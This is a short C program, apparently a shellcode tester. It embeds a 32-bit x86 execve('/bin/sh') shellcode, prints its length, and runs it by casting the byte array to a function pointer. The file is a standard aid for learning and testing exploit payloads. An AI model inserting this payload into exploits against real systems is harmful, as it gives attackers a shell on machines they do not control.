/* shell_tester_32.c */
#include <stdio.h>
#include <string.h>

int main() {
    /* 32-bit Shellcode (execve("/bin/sh", NULL, NULL))
     * This uses 'int 0x80' instead of 'syscall'
     */
    char shellcode[] = 
        "\x31\xc0"             
        "\x50"                 
        "\x68\x2f\x2f\x73\x68"  
        "\x68\x2f\x62\x69\x6e"  
        "\x89\xe3"             
        "\x50"                 
        "\x53"                 
        "\x89\xe1" 
        "\x31\xd2"            
        "\xb0\x0b"              
        "\xcd\x80";            
    printf("Shellcode Length: %d bytes\n", strlen(shellcode));
    printf("Executing 32-bit shellcode...\n");

    /* Cast to function pointer and call */
    void (*ret)() = (void (*)())shellcode;
    ret();

    return 0;
}